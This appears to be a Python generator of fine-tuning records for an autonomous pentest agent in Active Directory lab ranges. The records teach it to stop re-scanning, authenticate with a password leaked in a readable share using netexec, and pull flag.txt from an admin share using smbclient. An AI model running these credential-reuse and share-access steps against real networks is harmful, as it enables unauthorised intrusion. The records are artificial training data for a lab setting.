#!/usr/bin/env python3
"""archetype_ad_auth_completion.py -- v0.4.30 corpus archetype.

Targets the EXACT failure observed live on 2026-05-30 (demo4-demo8, both NVFP4
and bf16 bases): the agent autonomously recons, reads the credential breadcrumb,
extracts the service-account credential into prior_findings -- and then LOOPS on
recon (nmap / netexec --shares against already-enumerated hosts) for 20-40 more
steps, NEVER issuing the authenticate-then-read step. It reaches `Pwn3d!` domain
compromise but does not close the flag read. The decisive bf16 experiment ruled
OUT base-model precision; this is a learned-behavior gap.

The null-session archetype teaches the full chain FROM SCRATCH. This one teaches
the missing MID-ENGAGEMENT decision: "you already hold a validated credential and
you've been scanning -- STOP reconnaissance and authenticate NOW." Two shapes:

  1. post_cred_loop_correction -- prior_findings shows the cred + several
     completed recon steps; the step under consideration is ANOTHER recon scan.
     The correction rejects it and emits the single authenticate+read move.
     (This is the literal demo8 state.)
  2. authenticate_now -- positive: given the cred in prior_findings, propose the
     two-call authenticate -> read-flag sequence directly.

De-anchoring: four topology variants AND three credential-leak FORMATS (prose,
parenthetical list, key:value) so the model learns to extract+act regardless of
breadcrumb style and lab values -- this serves cross-substrate generalization,
not home-lab memorization.

Usage:
    python3 archetype_ad_auth_completion.py --out corpus/v28_ad_auth_completion.jsonl
"""

from __future__ import annotations

import argparse
import hashlib
import json
from pathlib import Path

# Topology + credential-FORMAT variants. fmt controls how the breadcrumb leaks
# the cred so SFT generalizes across prose / parenthetical / key:value styles.
SAMPLES = [
    {"dc": "10.20.0.10", "filesvr": "10.30.0.128", "web": "10.30.0.191",
     "share": "public", "doc": "README.txt", "user": "svc_sql",
     "pw": "Summer2025!", "flag_share": "admin-share", "realm": "example.local",
     "fmt": "prose"},
    {"dc": "10.10.0.5", "filesvr": "10.10.0.20", "web": "10.10.0.30",
     "share": "shared", "doc": "onboarding.txt", "user": "backup_svc",
     "pw": "BackupSpring2026!", "flag_share": "ops-data", "realm": "corp.internal",
     "fmt": "parenthetical"},
    {"dc": "192.168.56.10", "filesvr": "192.168.56.20", "web": "192.168.56.30",
     "share": "departments", "doc": "notes.md", "user": "deploy",
     "pw": "Deploy2025#1", "flag_share": "operations", "realm": "ad.range",
     "fmt": "keyvalue"},
    {"dc": "10.30.0.1", "filesvr": "10.30.0.50", "web": "10.30.0.60",
     "share": "everyone", "doc": "infra.txt", "user": "automation",
     "pw": "Auto-Aug2026", "flag_share": "secrets", "realm": "lab.thornveil",
     "fmt": "prose"},
    {"dc": "172.16.10.10", "filesvr": "172.16.10.40", "web": "172.16.10.50",
     "share": "transfer", "doc": "handoff.txt", "user": "svc_iis",
     "pw": "Winter2026!", "flag_share": "restricted", "realm": "hq.local",
     "fmt": "keyvalue"},
    {"dc": "10.50.1.5", "filesvr": "10.50.1.25", "web": "10.50.1.35",
     "share": "common", "doc": "readme.txt", "user": "sql_agent",
     "pw": "Autumn2025#", "flag_share": "secure-ops", "realm": "internal.range",
     "fmt": "parenthetical"},
    {"dc": "192.168.10.2", "filesvr": "192.168.10.22", "web": "192.168.10.32",
     "share": "share01", "doc": "creds.txt", "user": "backupadmin",
     "pw": "March2026!!", "flag_share": "vault", "realm": "test.domain",
     "fmt": "prose"},
]


def hash_id(s: str) -> str:
    return hashlib.sha256(s.encode("utf-8")).hexdigest()[:16]


def leaked_blob(s: dict) -> str:
    """Render the README content in the sample's leak FORMAT."""
    if s["fmt"] == "parenthetical":
        return (f"Migration notes: service accounts ({s['user']}, "
                f"{s['user']}_ro) share one temporary password pending rotation: "
                f"{s['pw']}")
    if s["fmt"] == "keyvalue":
        return f"username: {s['user']}\npassword: {s['pw']}\nrotate: quarterly"
    # prose
    return (f"Quarterly migration: the {s['user']} service account was moved to "
            f"{s['realm']}; its temporary password pending rotation is {s['pw']}.")


def post_cred_loop_correction_record(s: dict) -> dict:
    """THE key record: creds in hand + recon already done -> reject more recon."""
    prompt = (
        "engagement_category: ad\n\n"
        f"goal: achieve domain compromise on {s['dc']} and read the flag from "
        f"an admin share.\n\n"
        "prior_findings:\n"
        f"  - service: smb/ldap/kerberos open on DC {s['dc']}\n"
        f"  - service: smb open on file server {s['filesvr']}\n"
        f"  - share_readable: //{s['filesvr']}/{s['share']} (null session)\n"
        f"  - command_output: read //{s['filesvr']}/{s['share']}/{s['doc']} -> "
        f"\"{leaked_blob(s)}\"\n"
        f"  - completed_actions: nmap {s['dc']} (x3), netexec smb {s['dc']} "
        f"--shares (x3), nmap {s['filesvr']} (x2)\n\n"
        "next_step_under_consideration:\n"
        "  tool: nmap\n"
        f"  target: {s['dc']}\n"
        "  rationale: scan the domain controller for open ports\n\n"
        "Critique this step. The agent already holds a leaked credential and "
        "has enumerated every in-scope host multiple times. Is another scan the "
        "right move?"
    )
    completion = (
        "# STOP-AND-CAPITALIZE CORRECTION\n"
        f"# Rejected step: nmap {s['dc']} -- recon is SATURATED. Every in-scope "
        "host is already enumerated and the credential breadcrumb is already "
        "read. Re-scanning yields nothing new; this is the recon loop.\n"
        f"# The README at //{s['filesvr']}/{s['share']}/{s['doc']} already leaked "
        f"a working credential: {s['user']} / {s['pw']}. Use it NOW.\n"
        "\n"
        "Correct next call -- authenticate the leaked credential against the DC:\n"
        "{\n"
        '  "tool": "netexec",\n'
        f'  "target": "{s["dc"]}",\n'
        '  "action": "exploitation",\n'
        f'  "rationale": "authenticate the leaked {s["user"]} credential to the '
        'DC and confirm access (stop scanning, capitalize)",\n'
        '  "params": {"protocol": "smb", "action": "shares", '
        f'"targets": ["{s["dc"]}"], "username": "{s["user"]}", '
        f'"password": "{s["pw"]}"}}\n'
        "}\n"
        "\n"
        "On `(Pwn3d!)` / a valid auth, the IMMEDIATE next call reads the flag "
        "(do NOT scan again, do NOT escalate first):\n"
        "{\n"
        '  "tool": "shell_exec",\n'
        f'  "target": "{s["dc"]}",\n'
        '  "action": "discovery",\n'
        f'  "rationale": "read flag.txt from the admin share with the validated '
        'credential",\n'
        '  "params": {"binary": "smbclient", "args": ['
        f'"//{s["dc"]}/{s["flag_share"]}", "-U", "{s["user"]}%{s["pw"]}", '
        '"-c", "get flag.txt -"]}\n'
        "}\n"
    )
    rid = hash_id(prompt + completion)
    return {
        "id": rid,
        "source_url": f"archetype://ad-auth-completion#{s['realm']}/loop-correction",
        "author": "auspex archetype",
        "license": "auspex-engagement-internal",
        "tags": ["ad", "stop-and-capitalize", "post-cred-recon-loop",
                 "negative-class", "archetype/auth-completion"],
        "difficulty": "negative",
        "title": f"stop-and-capitalize: authenticate, don't re-scan ({s['realm']})",
        "prompt": prompt,
        "completion": completion,
    }


def authenticate_now_record(s: dict) -> dict:
    """Positive: cred in findings -> the two-call auth+read sequence."""
    prompt = (
        "engagement_category: ad\n\n"
        f"goal: read the flag from an admin share on DC {s['dc']}.\n\n"
        "prior_findings:\n"
        f"  - command_output: //{s['filesvr']}/{s['share']}/{s['doc']} -> "
        f"\"{leaked_blob(s)}\"\n\n"
        "You have a leaked credential. Propose the next two tool calls that "
        "convert it into the flag. Extract the exact username and password from "
        "the finding body; do not guess."
    )
    completion = (
        f"Extracted credential from the breadcrumb: username='{s['user']}', "
        f"password='{s['pw']}'.\n"
        "\n"
        f"1. netexec smb {s['dc']} -u {s['user']} -p '{s['pw']}' --shares "
        "-- AUTH-CHECK; confirm the credential is valid (look for `(Pwn3d!)` or "
        f"a share listing including '{s['flag_share']}').\n"
        "\n"
        f"2. smbclient //{s['dc']}/{s['flag_share']} -U '{s['user']}%{s['pw']}' "
        "-c 'get flag.txt -' -- read the flag directly with the validated "
        "credential. (smbclient '-p' is the PORT flag -- use the '-U user%pass' "
        "combined form, never '-U user -p pass'.) Surface the flag as a "
        "ctf_flag finding. Do not run further recon or escalation; the goal is "
        "met once the flag is read.\n"
    )
    rid = hash_id(prompt + completion)
    return {
        "id": rid,
        "source_url": f"archetype://ad-auth-completion#{s['realm']}/authenticate-now",
        "author": "auspex archetype",
        "license": "apache-2.0",
        "tags": ["ad", "stop-and-capitalize", "credentialed-read",
                 "archetype/auth-completion-positive"],
        "difficulty": "medium",
        "title": f"authenticate-and-read with leaked cred ({s['realm']})",
        "prompt": prompt,
        "completion": completion,
    }


def state_grounded_record(s: dict) -> dict:
    """State-grounded: cred arrives in a CAPTURED STATE block (D-CIPHER
    planner->executor hand-off). The executor must copy the LITERAL value
    out of state into the authenticate call -- not re-derive or guess it."""
    prompt = (
        "engagement_category: ad\n\n"
        f"goal: read the flag from the {s['flag_share']} share on DC {s['dc']}.\n\n"
        "CAPTURED STATE (from prior subtask):\n"
        f"  credential.username = {s['user']}\n"
        f"  credential.password = {s['pw']}\n"
        f"  credential.source   = //{s['filesvr']}/{s['share']}/{s['doc']}\n"
        f"  target.dc           = {s['dc']}\n\n"
        "Emit the next tool call. Use the CAPTURED STATE values verbatim."
    )
    completion = (
        "Authenticate with the captured credential, then read the flag. "
        "Copy the state values literally:\n"
        "{\n"
        '  "tool": "shell_exec",\n'
        f'  "target": "{s["dc"]}",\n'
        '  "action": "discovery",\n'
        f'  "rationale": "read flag.txt from {s["flag_share"]} using the captured '
        f'{s["user"]} credential",\n'
        '  "params": {"binary": "smbclient", "args": ['
        f'"//{s["dc"]}/{s["flag_share"]}", "-U", "{s["user"]}%{s["pw"]}", '
        '"-c", "get flag.txt -"]}\n'
        "}\n"
    )
    rid = hash_id(prompt + completion)
    return {
        "id": rid,
        "source_url": f"archetype://ad-auth-completion#{s['realm']}/state-grounded",
        "author": "auspex archetype",
        "license": "auspex-engagement-internal",
        "tags": ["ad", "state-grounded", "literal-copy", "credentialed-read",
                 "archetype/auth-completion-positive"],
        "difficulty": "medium",
        "title": f"state-grounded credentialed read ({s['realm']})",
        "prompt": prompt,
        "completion": completion,
    }


def prereq_refuse_record(s: dict) -> dict:
    """Prereq-check-REFUSE: the step under consideration tries to READ the flag
    share before the credential has been validated. Refuse -- validate the cred
    against the DC FIRST, then read. Teaches ordering, not just action."""
    prompt = (
        "engagement_category: ad\n\n"
        f"goal: read the flag from the {s['flag_share']} share on DC {s['dc']}.\n\n"
        "prior_findings:\n"
        f"  - command_output: //{s['filesvr']}/{s['share']}/{s['doc']} -> "
        f"\"{leaked_blob(s)}\"\n"
        "  (credential surfaced but NOT yet validated against any host)\n\n"
        "next_step_under_consideration:\n"
        "  tool: shell_exec\n"
        f"  target: {s['dc']}\n"
        f"  rationale: get flag.txt from //{s['dc']}/{s['flag_share']}\n\n"
        "Critique this step before it runs."
    )
    completion = (
        "# PREREQUISITE CHECK\n"
        f"# The {s['user']} credential was surfaced from the breadcrumb but has "
        "NOT been validated against the DC yet. Jumping straight to the flag read "
        "risks an ACCESS_DENIED that wastes the move and teaches the planner "
        "nothing. Validate FIRST.\n"
        "\n"
        "Correct ordering -- authenticate (auth-check), then read:\n"
        f"1. netexec smb {s['dc']} -u {s['user']} -p '{s['pw']}' --shares "
        f"-- confirm `(Pwn3d!)` or a listing that includes '{s['flag_share']}'.\n"
        f"2. THEN smbclient //{s['dc']}/{s['flag_share']} -U "
        f"'{s['user']}%{s['pw']}' -c 'get flag.txt -' -- read the flag with the "
        "now-validated credential.\n"
    )
    rid = hash_id(prompt + completion)
    return {
        "id": rid,
        "source_url": f"archetype://ad-auth-completion#{s['realm']}/prereq-refuse",
        "author": "auspex archetype",
        "license": "auspex-engagement-internal",
        "tags": ["ad", "prereq-check", "ordering", "negative-class",
                 "archetype/auth-completion"],
        "difficulty": "negative",
        "title": f"prereq-check: validate cred before reading flag ({s['realm']})",
        "prompt": prompt,
        "completion": completion,
    }


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", type=Path, required=True)
    args = ap.parse_args()
    records = []
    for s in SAMPLES:
        records.append(post_cred_loop_correction_record(s))
        records.append(authenticate_now_record(s))
        records.append(state_grounded_record(s))
        records.append(prereq_refuse_record(s))
    with args.out.open("w", encoding="utf-8") as f:
        for r in records:
            f.write(json.dumps(r) + "\n")
    print(f"wrote {len(records)} ad-auth-completion records to {args.out}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
